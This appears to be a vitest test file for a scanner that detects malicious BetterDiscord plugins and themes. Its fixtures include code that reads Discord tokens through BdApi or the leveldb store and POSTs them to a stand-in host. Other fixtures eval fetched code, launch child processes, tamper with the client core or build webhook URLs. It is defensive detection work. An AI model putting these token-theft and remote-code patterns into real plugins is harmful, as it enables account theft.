import { describe, expect, it } from 'vitest';
import { scanJs, ruleIds } from '../helpers.js';
import { scanText } from '../../src/analyze.js';
import { RULES } from '../../src/rules/index.js';

const plugin = (body: string) => `module.exports = class X { start() { ${body} } stop() {} };`;

describe('PS001 token access', () => {
  it('matches getToken lookups and calls', () => {
    expect(ruleIds(scanJs(plugin('BdApi.Webpack.getModule(m => m?.getToken).getToken();')))).toContain('PS001');
    expect(ruleIds(scanJs(plugin('BdApi.Webpack.getByKeys("getToken");')))).toContain('PS001');
  });
  it('matches iframe localStorage and token regexes', () => {
    expect(ruleIds(scanJs(plugin('const t = f.contentWindow.localStorage.token;')))).toContain('PS001');
    expect(ruleIds(scanJs(plugin('const r = /[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{27}/;')))).toContain('PS001');
  });
  it('matches leveldb reads', () => {
    expect(ruleIds(scanJs(`const fs = require("fs"); ${plugin('fs.readdirSync(base + "/Local Storage/leveldb");')}`))).toContain('PS001');
  });
  it('does not match getCurrentUser', () => {
    expect(ruleIds(scanJs(plugin('BdApi.Webpack.getModule(m => m.getCurrentUser).getCurrentUser();')))).toEqual([]);
  });
});

describe('PS002 webhook', () => {
  it('matches folded webhook URLs', () => {
    const r = scanJs(plugin('x = "https://discord.com/api/web" + "hooks/000/inert-fixture";'));
    const f = r.findings.find((x) => x.ruleId === 'PS002');
    expect(f).toBeDefined();
    expect(f!.reason).toMatch(/after deobfuscation/);
  });
  it('matches canary and discordapp hosts', () => {
    expect(ruleIds(scanJs(plugin('x = "https://canary.discordapp.com/api/webhooks/000/inert-fixture";')))).toContain('PS002');
  });
  it('does not match a webhook read from settings', () => {
    expect(ruleIds(scanJs(plugin('fetch(this.settings.webhookUrl, { method: "POST", body: "x" });')))).not.toContain('PS002');
  });
});

describe('PS003 outbound send', () => {
  it('reports a POST body to a non-Discord host as info', () => {
    const r = scanJs(plugin('fetch("https://example.invalid/c", { method: "POST", body: x });'));
    expect(r.findings.find((f) => f.ruleId === 'PS003')?.severity).toBe('info');
    expect(r.verdict).toBe('clean');
  });
  it('sees options kept in a variable first', () => {
    const sends = (s: string) => ruleIds(scanJs(plugin(s)), true).includes('PS003');
    expect(sends('const o = { method: "POST", body: x }; fetch("https://example.invalid/c", o);')).toBe(true);
    expect(sends('const o = {}; o.body = x; fetch("https://example.invalid/c", o);')).toBe(true);
    expect(sends('const o = { cache: "no-store" }; fetch("https://example.invalid/c", o);')).toBe(false);
  });
  it('does not match a GET with no body (update checks)', () => {
    expect(ruleIds(scanJs(plugin('fetch("https://raw.githubusercontent.com/a/b/main/x.plugin.js");')), true)).not.toContain('PS003');
  });
  it('does not match requests to Discord itself', () => {
    expect(ruleIds(scanJs(plugin('fetch("https://discord.com/api/v9/users/@me", { method: "PATCH", body: x });')), true)).not.toContain('PS003');
  });
});

describe('false alarms found on real plugins', () => {
  const token = 'const t = BdApi.Webpack.getModule(m => m?.getToken).getToken();';
  const xhr = (open: string) => plugin(`${token} const x = new XMLHttpRequest(); ${open} x.setRequestHeader("authorization", t); x.send("{}");`);
  it('a relative Discord API route is not a send to another host', () => {
    expect(scanJs(xhr('x.open("PATCH", "/api/v9/users/@me/settings");')).verdict).toBe('suspicious');
    expect(scanJs(plugin(`${token} fetch("/api/v9/users/@me/settings", { method: "PATCH", body: "{}" });`)).verdict).toBe('suspicious');
  });
  it('other relative or mixed URLs still count as a send', () => {
    for (const u of ['"//example.invalid/api/v9/users/x"', '"/api/webhooks/000/inert-fixture"', '"/api/v9/webhooks/000/inert-fixture"', '"/api/v9/users/../webhooks/000/inert-fixture"', '"/api/" + where', '"/\\\\example.invalid/x"', 'where']) {
      expect(scanJs(xhr(`x.open("POST", ${u});`)).verdict, u).toBe('dangerous');
    }
    expect(scanJs(xhr('x.open("POST", "https://example.invalid/c"); if (this.no) x.open("PATCH", "/api/v9/users/@me/settings");')).verdict).toBe('dangerous');
    expect(scanJs(plugin(`${token} require("https").request("/api/v9/users/@me/settings", { method: "POST" });`)).verdict).toBe('dangerous');
  });
  it('eval of a lone require in plain sight is not hidden code', () => {
    expect(scanJs(`var fs = () => eval('require("fs")'); ${plugin('fs().existsSync("x");')}`).verdict).toBe('clean');
  });
  it('that form still gives away what the module is used for', () => {
    expect(ruleIds(scanJs(`var cp = () => eval('require("child_process")'); ${plugin('cp().exec("echo inert");')}`))).toContain('PS005');
    expect(ruleIds(scanJs(`var fs = () => eval('require("fs")'); ${plugin('fs().readdirSync(base + "/Local Storage/leveldb");')}`))).toContain('PS001');
    expect(ruleIds(scanJs(`function fs() { return require("fs"); } ${plugin('fs().readdirSync(base + "/Local Storage/leveldb");')}`))).toContain('PS001');
    expect(ruleIds(scanJs(`var fs = () => eval(atob("cmVxdWlyZSgiZnMiKQ==")); ${plugin('fs().existsSync("x");')}`))).toContain('PS007');
  });
});

describe('PS004 remote code run', () => {
  it('matches a response reaching eval', () => {
    expect(ruleIds(scanJs(plugin('fetch(u).then(r => r.text()).then(t => eval(t));')))).toContain('PS004');
  });
  it('does not match eval of a constant (unwrapped by D7 instead)', () => {
    expect(ruleIds(scanJs(plugin('fetch(u); eval("1 + 1");')))).not.toContain('PS004');
  });
  it('does not match eval in an unrelated function', () => {
    const r = scanJs('module.exports = class X { a() { fetch(u); } b(s) { eval(s); } };');
    expect(ruleIds(r)).not.toContain('PS004');
  });
});

describe('PS005 shell launch', () => {
  it('matches child_process calls', () => {
    expect(ruleIds(scanJs(`const { exec } = require("child_process"); ${plugin('exec("echo inert");')}`))).toContain('PS005');
    expect(ruleIds(scanJs(plugin('require("child_process").spawn("echo");')))).toContain('PS005');
  });
  it('does not match shell.openExternal links', () => {
    expect(ruleIds(scanJs(plugin('require("electron").shell.openExternal("https://example.invalid");')))).toEqual([]);
  });
});

describe('PS006 core tamper', () => {
  it('matches writes to discord_desktop_core', () => {
    expect(scanJs(`const fs = require("fs"); ${plugin('fs.writeFileSync(dir + "/discord_desktop_core/index.js", x);')}`).verdict).toBe('dangerous');
  });
  it('treats plugin-folder writes after a download as self-update info', () => {
    const r = scanJs(`const fs = require("fs"); ${plugin('fetch(u).then(r => r.text()).then(b => fs.writeFileSync(require("path").join(BdApi.Plugins.folder, "X.plugin.js"), b));')}`);
    expect(r.findings.find((f) => f.ruleId === 'PS006')?.severity).toBe('info');
    expect(r.verdict).toBe('clean');
  });
  it('does not match BdApi.Data writes', () => {
    expect(ruleIds(scanJs(plugin('BdApi.Data.save("X", "k", 1);')), true)).toEqual([]);
  });
});

describe('PS007 obfuscation', () => {
  it('matches unresolved eval and unwrapped code', () => {
    expect(ruleIds(scanJs(plugin('eval(x);')))).toContain('PS007');
    expect(ruleIds(scanJs(plugin('eval("doThing()");')))).toContain('PS007');
  });
  it('does not match ordinary minified code', () => {
    expect(ruleIds(scanJs('!function(e,t){var n=e.a,r=t.b;function o(i){return i+n+r}e.c=o}(window,document);'))).toEqual([]);
  });
  it("ignores the Function('return this') idiom", () => {
    expect(ruleIds(scanJs('var g = Function("return this")();'))).toEqual([]);
  });
});

describe('PS008 theme remote content', () => {
  const css = (s: string) => scanText(s, { path: 't.theme.css', type: 'css-theme' }).report;
  it('flags imports from unknown hosts as suspicious', () => {
    expect(css('@import url("https://example.invalid/a.css");').verdict).toBe('suspicious');
  });
  it('keeps allowlisted hosts at info', () => {
    const r = css('@import url("https://fonts.googleapis.com/css2?family=Inter"); a{background:url(https://user.github.io/x.png)}');
    expect(r.verdict).toBe('clean');
    expect(r.findings.every((f) => f.severity === 'info')).toBe(true);
  });
  it('treats pictures on public image hosts as info, but not imports from them', () => {
    expect(css('a{background:url(https://i.imgur.com/x.png)}').verdict).toBe('clean');
    expect(css('@import url(https://i.imgur.com/x.css);').verdict).toBe('suspicious');
    expect(css('a{background:url(https://i.imgur.com.example.invalid/x.png)}').verdict).toBe('suspicious');
  });
  it('reads themes that open with a legacy //META line', () => {
    const meta = '//META{"name":"X","author":"a"}*//\n';
    expect(css(`${meta}a{color:red}`).verdict).toBe('clean');
    expect(css(`${meta.trim()}{}\na{color:red}`).verdict).toBe('clean');
    const r = css(`${meta}@import "https://example.invalid/a.css";`);
    expect(r.findings.map((f) => [f.ruleId, f.original.line])).toEqual([['PS008', 2]]);
  });
  it('never reaches dangerous', () => {
    expect(css('@import "https://example.invalid/a.css"; @import url(//example.invalid/b.css);').verdict).toBe('suspicious');
  });
});

describe('scoring', () => {
  it('token read plus send in one function is dangerous', () => {
    const r = scanJs(plugin('const t = BdApi.Webpack.getModule(m => m?.getToken).getToken(); fetch("https://example.invalid/c", { method: "POST", body: t });'));
    expect(r.verdict).toBe('dangerous');
    expect(r.combinations[0].scope).toBe('function');
  });
  it('the same pair across functions is still dangerous, at file scope', () => {
    const r = scanJs('module.exports = class X { a() { return BdApi.Webpack.getModule(m => m?.getToken).getToken(); } b(t) { fetch("https://example.invalid/c", { method: "POST", body: t }); } };');
    expect(r.verdict).toBe('dangerous');
    expect(r.combinations[0].scope).toBe('file');
  });
  it('a file that fails to parse is suspicious, not skipped', () => {
    const r = scanJs('module.exports = class { start() { ');
    expect(r.verdict).toBe('suspicious');
    expect(r.analysisComplete).toBe(false);
  });
  it('every rule has an id, name and description', () => {
    expect(RULES.map((r) => r.id)).toEqual(['PS001', 'PS002', 'PS003', 'PS004', 'PS005', 'PS006', 'PS007', 'PS008']);
    for (const r of RULES) expect(r.description.length).toBeGreaterThan(20);
  });
});
